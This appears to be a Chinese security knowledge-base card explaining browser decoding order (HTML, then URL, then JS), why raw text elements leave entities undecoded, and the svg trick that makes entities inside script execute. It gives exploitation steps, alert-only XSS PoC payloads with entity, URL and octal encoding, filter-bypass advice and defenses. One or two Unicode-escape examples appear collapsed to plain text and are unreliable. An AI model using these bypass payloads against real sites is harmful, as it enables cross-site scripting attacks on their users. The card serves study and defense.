---
id: web-generic-xss-decode-order-html-url-js-svg-entity
title: 浏览器三段解码顺序与 SVG 黑魔法：HTML→URL→JS 编码的上下文差异、raw text 元素不解码实体，svg 外部元素切 XML 解析后 script 内实体才生效
type: scenario
domain: web
path: web/generic/xss
technique: xss-decoding-order-context-svg-entity-decode
tags:
- xss
- encoding
- html-entity
- url-encoding
- unicode
- svg
- rcdata
- dom-xss
- filter-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:36:11+08:00'
  notes: 已对照 9105 原文与全部可用图片核对：img11 普通 script 内实体 alert 不弹窗；img12 <svg><script> 内同一实体串成功弹窗；img13 DOM 中 svg script 实体已解码为 alert("xss")；img03/04/06 RCDATA/raw text 实体与标签不解码；img07/08 八进制/十六进制在 script/伪协议不执行；img09 innerHTML DOM 环境执行。HTML→URL→JS 三段解码、伪协议头不可 URL 编码但可 HTML 编码、Unicode/八进制/十六进制差异、混合编码逐层示例均与原文一致。修正：卡内两处 \u0061 被吞成 a（JS 编码能力与混合编码段落），已补回 Unicode 转义表述。dedup：与 filter-bypass-encoding-obfuscation（字符级替换/实体）、uppercase-transform-entity-long-s、apos-entity 等卡主题不同，非同一链；dup-scan 无 pair。原文 img05/img10 源文件缺失（正文对应空 image 占位），已在 staging notes 记录。未复现。
url: /docs/web/generic/xss/web-generic-xss-decode-order-html-url-js-svg-entity/
draft: false
kb_aliases:
- XSS 解码顺序
- HTML URL JS 三段解码
- SVG 实体解码绕过
- script 标签实体不解码
- RCDATA 实体解码
- 八进制十六进制只在 DOM 生效
---

## 一句话结论

浏览器对 `href`/`src` 等位置的 `javascript:` 伪协议按 HTML 解码 → URL 解码 → JS 解码三段依次处理，而脚本/样式属于 raw text 元素，其内部的 HTML 实体不会被解码；但 `svg` 属于外部元素，解析器切换到 XML 模式，实体在 XML 解析阶段被解码后再进入标签状态，因此 `<svg><script>&#97;&#108;&#101;&#114;&#116;(&#34;xss&#34;)</script>` 会执行——这就是“HTML 实体编码的 script 内容在普通 script 里无效、加 svg 前缀后生效”的原因。同时 JS 的八进制/十六进制转义只在 DOM（innerHTML）或 eval/setTimeout 等字符串执行环境中生效，Unicode 转义则可用于 script 源码与伪协议。

## 原理

- **解析顺序**：对 `<a href=javascript:...>`，浏览器先做 HTML 解码（属性值中的字符引用），再由 URL 解析器做 URL（percent）解码，最后因资源类型为 JavaScript 进入 JS 解析器做 JS 解码。因此同一段 payload 可以在三个层次分别编码并叠加。
- **HTML 实体的生效位置**：HTML 解析器是状态机，实体只在「数据状态」「属性值状态」「RCDATA 状态」中被解码；RCDATA 元素是 `<textarea>`、`<title>`；raw text 元素是 `<script>`、`<style>`，其内容按纯文本处理，除非遇到对应的 `</script>`/`</style>` 结束标签，其余 `<` 不会进入标签开始状态，实体也不会被解码。因此 `<script>&#97;lert(1)</script>` 只会是文本。
- **SVG 黑魔法**：`<svg>` 是外部元素（foreign element），解析器切换为 XML 解析规则，字符引用（实体）在 XML 阶段解码并重新进入标签/文本状态。于是 `<svg><script>&#97;&#108;&#101;&#114;&#116;(&#34;xss&#34;)</script>` 中的实体被还原为 `alert("xss")` 并执行。这同时解释了为什么在 RCDATA/raw text 中直接拼标签或实体都无效，而 svg 包一层就行（华东北 Web2 即此考点）。
- **编码能力差异**：
  - HTML 编码：十进制 `&#106;`、十六进制 `&#x6A;`，可省略分号；只对 HTML 状态内字符有效。
  - URL 编码（`%61`）：只对 URL 组件生效，不能编码协议名 `javascript:` 本体，否则 URL 解析器无法识别协议类型；但协议名可以用 HTML 编码。
  - JS 编码：`a`（Unicode 转义）可用于 script 源码与伪协议；八进制 `\141`、十六进制 `\x61` 在普通 `<script>`/伪协议中不会执行，需放在 DOM 的 `innerHTML` 解析环境，或 `eval()`、`setTimeout()`、`setInterval()` 等把字符串当代码执行的 sink 中。
- **混合编码**：利用三段解码顺序，可以对 `javascript:` 做 HTML 编码、对 `alert` 做 URL 编码/Unicode 编码；还可以先对 `alert` 做 Unicode 编码，再把 `alert` 整体 URL 编码，最后对整串做 HTML 编码，浏览器逐层还原后执行。
- **防御含义**：只做 HTML 实体转义对 raw text 元素内的注入无效（因为不会被解码），而 `svg`/XML 环境会把实体还原；反过来，只过滤 `<script>` 与字面关键字时，实体+svg 即可绕过。防护必须按输出上下文分别编码，并配合 CSP。

## 触发条件

- 应用存在 XSS 注入点，过滤为关键字/字面量黑名单或只对单一编码做处理；
- 注入内容到达 HTML 解析器（浏览器按 HTML 解析响应），且未被上下文正确的输出编码；
- 输出上下文属于以下之一：属性中的 `javascript:` URL（三段解码）、RCDATA/raw text 元素内（实体不解码，需要闭合标签或 svg）、DOM 的 innerHTML/eval 类 sink（八/十六进制转义可用）；
- 目标浏览器按标准 HTML5 解析（现代浏览器均支持 svg 外部元素与实体解码行为）。

## 利用步骤

1. 判断输出上下文：属性值内、标签之间、`<script>` 内、`<textarea>/<title>` 内，或 DOM sink。
2. 对属性中的 `javascript:` 场景，依次尝试：原文→URL 编码参数部分（协议名不编码）→HTML 实体编码协议名→JS Unicode 编码函数名→多层混合编码。
3. 对 script 原始文本元素内部被转义的场景，先确认能否闭合 `</script>`；若只能留在元素内部，尝试在 payload 前加 `<svg>`，让解析器切换 XML 模式解码实体。
4. 对 DOM/innerHTML 或 eval sink，使用 `\141\154\145\162\164`（八进制）/`\x61...`（十六进制）或整段 Unicode 编码，把 `<iframe src=javascript:...>` 等向量整体编码后注入。
5. 在目标浏览器验证执行；注意 CSP 是否禁止内联脚本/事件。

## PoC

HTML 实体（属性值/数据状态中生效）：

```html
<a href=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#34;&#120;&#115;&#115;&#34;&#41;>test</a>
<a href=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72;&#x74;&#x28;&#x22;&#x78;&#x73;&#x73;&#x22;&#x29>test</a>
```

URL 编码（伪协议头不编码）：

```html
<a href=javascript:%61%6c%65%72%74%28%22%78%73%73%22%29>test</a>
<iframe src="javascript:%61%6c%65%72%74%28%22%78%73%73%22%29"></iframe>
```

JS 编码（Unicode 可用于 script；八/十六进制需 DOM/eval）：

```html
<script>alert("xss")</script>
<script>eval("\141\154\145\162\164\50\42\170\163\163\42\51")</script>
```

raw text 元素实体不解码（不触发）：

```html
<script>&#97;&#108;&#101;&#114;&#116;&#40;&#34;&#120;&#115;&#115;&#34;&#41;</script>
<textarea>&#60;script&#62;alert("xss")&#60;/script&#62;</textarea>
```

SVG 外部元素切换 XML 解析后触发：

```html
<svg><script>&#97;&#108;&#101;&#114;&#116;(&#34;xss&#34;)</script>
```

混合编码（HTML 编码协议名 + URL 编码参数）：

```html
<a href=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;%61%6c%65%72%74%28%22%78%73%73%22%29>test</a>
```

```html
<a href=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert("xss")>test</a>
```

## 变体与关联

- 变体：DOM XSS 中把整段 `<iframe src=javascript:alert('xss')></iframe>` 分别做 Unicode/八进制/十六进制编码后赋给 `innerHTML`，任何编码都可执行；`eval`/`setTimeout` 等价。
- 变体：SVG 内 `<script>` 的实体解码还可配合 `<foreignObject>`、事件属性等载体；RCDATA 元素需先闭合 `</textarea>`/`</title>`。
- 关联：[[web-generic-xss-filter-bypass-encoding-obfuscation]]——黑名单/双写/大小写/空白替代的通用绕过，本卡补充解码顺序与上下文状态机的原理层。
- 关联：[[web-generic-xss-apos-entity-attribute-js-breakout]]——属性内联 JS 的实体解码顺序闭合。
- 关联：[[web-generic-xss-scriptless-execution-vectors]]、[[web-generic-xss-svg-animation-blacklist-bypass]]——SVG/事件等无 script 载体。
- 边界：CSP 禁止内联脚本/事件时失效；应用做了上下文输出编码（如 htmlspecialchars + JS/URL 编码）时实体与编码会被转义为文本。

## 检测与防御

- 检测：请求中出现多层编码组合（`&#x`/`&#`+`%`+`\u`/`\x`/八进制）、`<svg><script>`、`javascript:` 的实体/URL 混合形态；审计“先替换关键字后输出”的过滤实现。
- 防御：按输出上下文做编码（HTML 实体、属性、URL、JS 字符串/代码、CSS），不要试图用黑名单覆盖编码变体；富文本使用白名单 sanitizer（DOMPurify 等）并做解析级校验。
- 防御：部署 CSP（禁用 inline/unsafe-eval，使用 nonce/hash），对 SVG 上传/内联做清洗或禁止；Cookies 设置 HttpOnly 降低 XSS 窃取会话的影响。
